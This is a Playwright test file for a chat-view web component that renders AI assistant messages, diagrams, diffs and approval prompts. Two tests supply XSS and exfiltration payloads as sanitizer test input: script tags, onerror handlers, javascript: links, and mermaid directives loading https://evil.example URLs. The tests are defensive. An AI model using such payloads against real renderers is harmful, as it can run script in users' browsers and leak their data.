import { expect, test, type Page } from "@playwright/test";
import { pagesPort } from "./ports";

// <chakra-chat-view> on a page that has no chakra server.
const url = `http://127.0.0.1:${pagesPort}/view.html`;

const set = (page: Page, state: object) => page.evaluate((s) => void ((document.querySelector("chakra-chat-view") as any).state = s), state);
const sent = (page: Page) => page.evaluate(() => (window as any).sent);
const at = (page: Page) => page.locator(".log").evaluate((l) => ({ top: l.scrollTop, end: l.scrollHeight - l.clientHeight }));

const answer = "## Binaries\n\n| name | path |\n|---|---|\n| agentchat | `surfaces/chat` |\n\n```go\nfunc main() {}\n```";
const long = Array.from({ length: 60 }, (_, i) => `line ${i}`).join("\n\n");

test.beforeEach(async ({ page }) => {
  await page.goto(url);
  await page.waitForFunction(() => customElements.get("chakra-chat-view"));
});

test("a message is plain while it streams, and formatted when it is complete", async ({ page }) => {
  await set(page, { items: [{ role: "user", text: "**which?**" }], streaming: answer });
  await expect(page.locator(".line.streaming")).toContainText("## Binaries");
  await expect(page.getByRole("table")).toHaveCount(0);
  await set(page, { items: [{ role: "user", text: "**which?**" }, { role: "assistant", text: answer }] });
  await expect(page.locator(".line.streaming")).toHaveCount(0);
  await expect(page.getByRole("heading", { name: "Binaries" })).toBeVisible();
  await expect(page.getByRole("cell", { name: "surfaces/chat" })).toBeVisible();
  await expect(page.locator(".line.user")).toHaveText("**which?**");
  await expect(page.getByText("my agents")).toBeVisible();
});

test("an unsafe message runs nothing and makes no request", async ({ page }) => {
  const requests: string[] = [];
  page.on("request", (r) => requests.push(r.url()));
  await set(page, {
    items: [
      {
        role: "assistant",
        text: "<script>window.hit = 1</script>\n\n<img src=x onerror='window.hit = 2'>\n\n[click](javascript:window.hit=3)\n\n![pixel](https://evil.example/?q=secret)\n\n<style>* { display: none }</style>",
      },
    ],
  });
  await expect(page.getByRole("link", { name: "image: pixel" })).toBeVisible();
  await expect(page.getByRole("link")).toHaveCount(1);
  await expect(page.locator(".log script, .log img, .log style")).toHaveCount(0);
  await page.waitForTimeout(300);
  expect(requests).toEqual([]);
  expect(await page.evaluate(() => (window as any).hit)).toBeUndefined();
});

test("the log follows new text only from its end", async ({ page }) => {
  await set(page, { items: [{ role: "assistant", text: long }] });
  let pos = await at(page);
  expect(pos.end).toBeGreaterThan(500);
  expect(pos.end - pos.top).toBeLessThan(2);
  await set(page, { items: [{ role: "assistant", text: long }], streaming: "more\n\nand more" });
  pos = await at(page);
  expect(pos.end - pos.top).toBeLessThan(2);

  await page.locator(".log").evaluate((l) => l.scrollTo(0, 100));
  await page.waitForTimeout(100);
  await set(page, { items: [{ role: "assistant", text: long }, { role: "assistant", text: long }] });
  expect((await at(page)).top).toBe(100);

  // The user's own message brings the log back to its end.
  await page.getByRole("textbox", { name: "message" }).fill("next");
  await page.keyboard.press("Enter");
  pos = await at(page);
  expect(pos.end - pos.top).toBeLessThan(2);
});

test("what the user does reaches the page", async ({ page }) => {
  const ask = {
    id: 7,
    message: "run it?",
    fields: [{ name: "always", title: "always", value: false }],
    actions: [{ action: "accept", label: "Approve", primary: true }, { action: "decline", label: "Decline" }],
  };
  await set(page, { items: [], ask, stoppable: true, notice: "answered on phone", dismissible: true });
  await page.getByRole("checkbox", { name: "always" }).check();
  await page.getByRole("button", { name: "Approve" }).click();
  await page.getByRole("button", { name: "Stop the turn" }).click();
  await page.getByRole("button", { name: "Dismiss" }).click();
  expect(await sent(page)).toEqual([
    ["chat-field", { id: 7, name: "always", value: true }],
    ["chat-ask", { id: 7, action: "accept" }],
    ["chat-stop", null],
    ["chat-dismiss", null],
  ]);

  // A busy page keeps what the user typed.
  await set(page, { items: [], busy: true });
  await expect(page.getByRole("dialog")).toHaveCount(0);
  const box = page.getByRole("textbox", { name: "message" });
  await box.fill("wait for it");
  await page.keyboard.press("Enter");
  await expect(box).toHaveValue("wait for it");
  await set(page, { items: [] });
  await page.getByRole("button", { name: "Send" }).click();
  await expect(box).toHaveValue("");
  expect((await sent(page)).slice(4)).toEqual([["chat-send", { text: "wait for it" }]]);
});

test("a link asks the page first, and a path only tells it", async ({ page, context }) => {
  await page.evaluate(() => {
    const view = document.querySelector("chakra-chat-view") as any;
    view.pathLinks = true;
    view.addEventListener("chat-link", (e: Event) => e.preventDefault(), { once: true });
    view.state = { items: [{ role: "assistant", text: "[web](http://127.0.0.1:1/x) and [main.go](cmd/main.go)" }] };
  });
  await page.getByRole("link", { name: "web" }).click();
  await page.getByRole("link", { name: "main.go" }).click();
  expect(await sent(page)).toEqual([
    ["chat-link", { href: "http://127.0.0.1:1/x", path: false }],
    ["chat-link", { href: "cmd/main.go", path: true }],
  ]);
  expect(context.pages()).toHaveLength(1);
  expect(page.url()).toBe(url);
});

test("a page's own colors and buttons don't mix with the view's", async ({ page }) => {
  await page.addStyleTag({ content: ":root { --bg: rgb(1, 2, 3) } chakra-chat-view { --chakra-bg: var(--bg) }" });
  await expect(page.locator("chakra-chat-view")).toHaveCSS("background-color", "rgb(1, 2, 3)");
  await page.evaluate(() => {
    const stop = Object.assign(document.createElement("button"), { className: "stop", textContent: "stop the music" });
    (document.querySelector("chakra-chat-view") as any).state = { items: [{ role: "card", node: stop }] };
  });
  await page.getByRole("button", { name: "stop the music" }).click();
  expect(await sent(page)).toEqual([]);
});

test("thinking stays open while it grows", async ({ page }) => {
  await set(page, { items: [{ role: "thinking", text: "hm" }] });
  await page.getByText("thinking").click();
  await expect(page.getByText("hm", { exact: true })).toBeVisible();
  await set(page, { items: [{ role: "thinking", text: "hm, so" }] });
  await expect(page.getByText("hm, so")).toBeVisible();
});

test("Copy takes the code, and an unchanged message keeps its element", async ({ page, context }) => {
  await context.grantPermissions(["clipboard-read", "clipboard-write"]);
  await set(page, { items: [{ role: "assistant", text: answer }] });
  await page.locator(".line.assistant").evaluate((l) => ((l as any).mine = true));
  await page.getByRole("button", { name: "Copy" }).click();
  await expect(page.getByRole("button", { name: "Copied" })).toBeVisible();
  expect(await page.evaluate(() => navigator.clipboard.readText())).toBe("func main() {}");
  await set(page, { items: [{ role: "assistant", text: answer }, { role: "tool", text: "read_file · done", status: "done" }], streaming: "x" });
  expect(await page.locator(".line.assistant").first().evaluate((l) => (l as any).mine)).toBe(true);
});

test("a page draws its own kind of block, and a block that fails shows its source", async ({ page, context }) => {
  await context.grantPermissions(["clipboard-read", "clipboard-write"]);
  await set(page, { items: [{ role: "assistant", text: "```shout\nhi there\n```\n\n```broken\nsource stays\n```" }] });
  const blocks = page.locator(".code");
  await expect(blocks.nth(0).locator("b")).toHaveText("HI THERE");
  await expect(blocks.nth(1).locator("pre")).toHaveText("source stays");
  await expect(blocks.nth(1)).toContainText("This broken block can't be drawn: no such shape");
  await blocks.nth(0).getByRole("button", { name: "Copy" }).click();
  await expect(blocks.nth(0).getByRole("button", { name: "Copied" })).toBeVisible();
  expect(await page.evaluate(() => navigator.clipboard.readText())).toBe("hi there");
});

test("code and diffs are colored for the background they are on", async ({ page }) => {
  const items = [{ role: "assistant", text: "```go\nfunc main() {}\n```\n\n```diff\n@@ -1 +1 @@\n-old\n+new\n```\n\n```nope\nplain\n```" }];
  await set(page, { items });
  const word = page.locator(".hl-keyword", { hasText: "func" });
  await expect(word).toBeVisible();
  await expect(page.locator(".diff .add")).toHaveText("+new");
  const [del, add] = await Promise.all([".del", ".add"].map((c) => page.locator(c).boundingBox()));
  expect(add!.y).toBeGreaterThan(del!.y); // one line under the other
  await expect(page.locator(".diff .del")).toHaveText("-old\n");
  await expect(page.locator(".code").nth(2).locator("pre")).toHaveText("plain");
  await expect(word).toHaveCSS("color", "rgb(130, 80, 223)");
  // The system's theme is light, and the page's own color is dark.
  await page.addStyleTag({ content: "chakra-chat-view { --chakra-bg: #111; --chakra-fg: #eee }" });
  await set(page, { items: [...items] });
  await expect(word).toHaveCSS("color", "rgb(210, 168, 255)");
});

test("each kind of diagram is drawn, and a broken or unknown one shows its source", async ({ page }) => {
  const diagrams = [
    "graph TD\n  A[Start] --> B{ok?}\n  B -->|yes| C[Done]",
    "sequenceDiagram\n  A->>B: hi",
    "classDiagram\n  Animal <|-- Duck",
    "stateDiagram-v2\n  [*] --> Idle",
    "erDiagram\n  USER ||--o{ ORDER : places",
    "gantt\n  title Plan\n  section A\n  Work :a1, 2026-01-01, 3d",
    'pie\n  "a" : 1\n  "b" : 2',
  ];
  await set(page, { items: [...diagrams, "graph TD\n  A[", "mindmap\n  root"].map((d) => ({ role: "assistant", text: `\`\`\`mermaid\n${d}\n\`\`\`` })) });
  await expect(page.locator(".diagram img")).toHaveCount(diagrams.length);
  for (const img of await page.locator(".diagram img").all()) expect((await img.boundingBox())!.width).toBeGreaterThan(20);
  await expect(page.locator(".block-error")).toHaveCount(2);
  await expect(page.locator(".code").nth(7).locator("pre")).toHaveText("graph TD\n  A[");
  await expect(page.locator(".code").nth(8).locator("pre")).toHaveText("mindmap\n  root");
  // Mermaid draws outside the view first, and leaves nothing there.
  expect(await page.evaluate(() => [...document.body.children].map((e) => e.tagName))).toEqual(["CHAKRA-CHAT-VIEW", "SCRIPT"]);
});

test("an unsafe diagram runs nothing and makes no request", async ({ page }) => {
  const requests: string[] = [];
  page.on("request", (r) => !r.url().startsWith("data:") && requests.push(r.url()));
  const unsafe = [
    'flowchart TD\n  A@{ img: "https://evil.example/a.png", label: "x", w: 60, h: 60 }',
    'flowchart TD\n  A["<img src=https://evil.example/b.png onerror=window.hit=1>"]',
    '%%{init: {"themeCSS": ".node{background:url(https://evil.example/c.png)}"}}%%\nflowchart TD\n  A-->B',
    '%%{init: {"securityLevel":"loose"}}%%\nflowchart TD\n  A["<img src=x onerror=window.hit=2>"]\n  click A "javascript:window.hit=3"',
    "sequenceDiagram\n  A->>B: hi\n  Note over A: <img src=https://evil.example/d.png>",
  ];
  await set(page, { items: unsafe.map((d) => ({ role: "assistant", text: `\`\`\`mermaid\n${d}\n\`\`\`` })) });
  await expect(page.locator(".diagram img")).toHaveCount(unsafe.length);
  await page.locator(".diagram img").nth(3).click();
  await page.waitForTimeout(300);
  expect(requests).toEqual([]);
  expect(await page.evaluate(() => (window as any).hit)).toBeUndefined();
});

test("a diagram opens full screen, zooms and moves", async ({ page }) => {
  await set(page, { items: [{ role: "assistant", text: "```mermaid\ngraph TD\n  A[Start] --> B{ok?}\n```" }] });
  await page.getByRole("button", { name: "Open the diagram full screen" }).click();
  const view = page.getByRole("dialog", { name: "Diagram" });
  const pic = view.getByRole("img");
  const box = async () => (await pic.boundingBox())!;
  const first = await box();
  const screen = page.viewportSize()!;
  expect(Math.abs(first.x + first.width / 2 - screen.width / 2)).toBeLessThan(2);

  await view.getByRole("button", { name: "Zoom in" }).click();
  expect((await box()).width).toBeCloseTo(first.width * 1.25, 0);
  await page.mouse.move(first.x + 10, first.y + 10);
  await page.mouse.wheel(0, -200);
  await expect.poll(async () => (await box()).width).toBeGreaterThan(first.width * 1.5);
  const zoomed = await box();
  await page.mouse.down();
  await page.mouse.move(first.x + 60, first.y + 40);
  await page.mouse.up();
  expect((await box()).x - zoomed.x).toBeCloseTo(50, 0);
  await view.getByRole("button", { name: "Reset the view" }).click();
  expect((await box()).width).toBeCloseTo(first.width, 0);
  await page.keyboard.press("Escape");
  await expect(view).toHaveCount(0);
  await expect(page.locator(".viewer img")).toHaveCount(0);
});

test("a long message shows its start, and Expand opens all of it", async ({ page, context }) => {
  await context.grantPermissions(["clipboard-read", "clipboard-write"]);
  const code = Array.from({ length: 3000 }, (_, i) => `line ${i}`).join("\n");
  const pasted = Array.from({ length: 200 }, (_, i) => `row ${i}`).join("\n");
  await set(page, { items: [{ role: "assistant", text: `## Log\n\n\`\`\`diff\n${code}\n\`\`\`\n\nthe end` }, { role: "user", text: pasted }] });
  const log = page.getByRole("log");
  await expect(log.locator(".dl")).toHaveCount(39); // the page has none of the other lines
  await expect(log).not.toContainText("the end");
  await expect(log.locator(".line.user")).not.toContainText("row 41");
  // Copy still takes the whole block.
  await log.getByRole("button", { name: "Copy" }).click();
  await expect(log.getByRole("button", { name: "Copied" })).toBeVisible();
  expect(await page.evaluate(() => navigator.clipboard.readText())).toBe(code);

  const view = page.getByRole("dialog", { name: "Message" });
  await log.getByRole("button", { name: "Expand (3006 lines)" }).click();
  await expect(view.locator(".dl")).toHaveCount(3000);
  await expect(view).toContainText("the end");
  await view.getByRole("button", { name: "Close" }).click();
  await expect(page.locator(".dl")).toHaveCount(39);
  await log.getByRole("button", { name: "Expand (200 lines)" }).click();
  await expect(view).toContainText("row 199");
  await page.keyboard.press("Escape");

  await page.evaluate((text) => {
    const v = document.querySelector("chakra-chat-view") as any;
    v.maxLines = Infinity;
    v.state = { items: [{ role: "assistant", text }] };
  }, long);
  await expect(log).toContainText("line 59");
  await expect(log.getByRole("button", { name: /Expand/ })).toHaveCount(0);
});

test("a question's diff is colored, and the rest of the question is text", async ({ page }) => {
  const message = "Apply 2 changes to a.md?\n\nChange 1:\n```diff\n  - ```\n  + ```diff\n  +   x\n  + ```\n```\n\nChange 2:\n```diff\n  - <b>old</b>\n```\n";
  await set(page, { items: [], ask: { id: "1", message, actions: [{ action: "accept", label: "Approve", primary: true }] } });
  const ask = page.locator(".ask-msg");
  await expect(ask.locator(".add")).toHaveText(["+ ```diff\n", "+   x\n", "+ ```"]);
  await expect(ask.locator(".del")).toHaveText(["- ```\n", "- <b>old</b>"]);
  await expect(ask).toContainText("Change 2:");
  // Text that no host marked is not a diff.
  await set(page, { items: [], ask: { id: "2", message: "Write list.md:\n  - item\n  ```diff\n  - x\n  ```", actions: [] } });
  await expect(ask).toContainText("- item");
  await expect(ask.locator(".diff")).toHaveCount(0);
});

test.describe("on a phone", () => {
  test.use({ viewport: { width: 390, height: 700 }, hasTouch: true });

  test("two fingers zoom a diagram", async ({ page }) => {
    await set(page, { items: [{ role: "assistant", text: "```mermaid\ngraph LR\n  A --> B --> C --> D --> E --> F\n```" }] });
    await page.getByRole("button", { name: "Open the diagram full screen" }).tap();
    const pic = page.getByRole("dialog").getByRole("img");
    const first = (await pic.boundingBox())!;
    expect(first.width).toBeLessThanOrEqual(391); // it fits the screen
    const cdp = await page.context().newCDPSession(page);
    const touch = (type: string, ...xs: number[]) =>
      cdp.send("Input.dispatchTouchEvent", { type: type as "touchStart", touchPoints: xs.map((x, id) => ({ x, y: 350, id })) });
    await touch("touchStart", 170, 220);
    await touch("touchMove", 145, 245);
    await touch("touchMove", 120, 270);
    await touch("touchEnd");
    expect((await pic.boundingBox())!.width / first.width).toBeCloseTo(3, 0);
  });
});
